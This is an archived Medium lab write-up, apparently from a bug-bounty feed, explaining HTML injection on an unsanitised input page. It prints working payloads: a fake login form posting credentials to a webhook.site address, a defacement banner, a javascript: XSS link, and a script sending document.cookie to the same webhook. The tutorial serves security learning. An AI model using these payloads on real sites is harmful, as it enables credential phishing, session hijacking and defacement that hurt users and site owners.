# HTML Injection

- **Source URL:** https://medium.com/@fatimahasan022/html-injection-33a2ba6d7562?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250905085502/https://medium.com/@fatimahasan022/html-injection-33a2ba6d7562?source=rss------bug_bounty-5
- **Fetched:** 2026-12-15
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9603 (id 9603)
- **Method:** trafilatura readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# HTML Injection

**HTML injection happens when a website shows user input without checking or cleaning it first.**

This can happen in two ways:

1. When the website shows saved user input (like a comment from the database).
2. When the website shows input directly using JavaScript.

When users have full control over how their input is shown on a website, they can insert HTML code that the browser will display as part of the page.

**Example Lab**

This is a web application that displays whatever input we provide.

Let’s check the functionality.

The input we provide is displayed directly on the page.

Let’s inspect the source code to see if any input sanitization is being applied.

It’s clear that no input sanitization is being performed.

Let’s test the application for HTML Injection .

```
<form action="https://webhook.site/98abba44-23e7-4d0e-90f2-b58009155871" method="POST">
  <input type="text" name="username" placeholder="Username"><br>
  <input type="password" name="password" placeholder="Password"><br>
  <input type="submit" value="Login">
</form>
```
This payload creates a fake login page. When a user enters their credentials, the data is sent to our webhook server.

Let’s check the webhook server to see if we’ve received the credentials.

We got the credentials !

Now let’s perform another attack which will deface the website .

Here is the payload used .


<h1 style="color:red;text-align:center;">Hacked by Fatma</h1><p style="text-align:center;">This site has been defaced</p>;
**Bonus !**

Let’s check for XSS.

`<a href="javascript:alert('XSS')">Click me</a>`
The XSS is successful.

`<script>fetch('https://webhook.site/98abba44-23e7-4d0e-90f2-b58009155871?cookie=' + document.cookie)</script>`
The above payload can be used to steal the cookie.
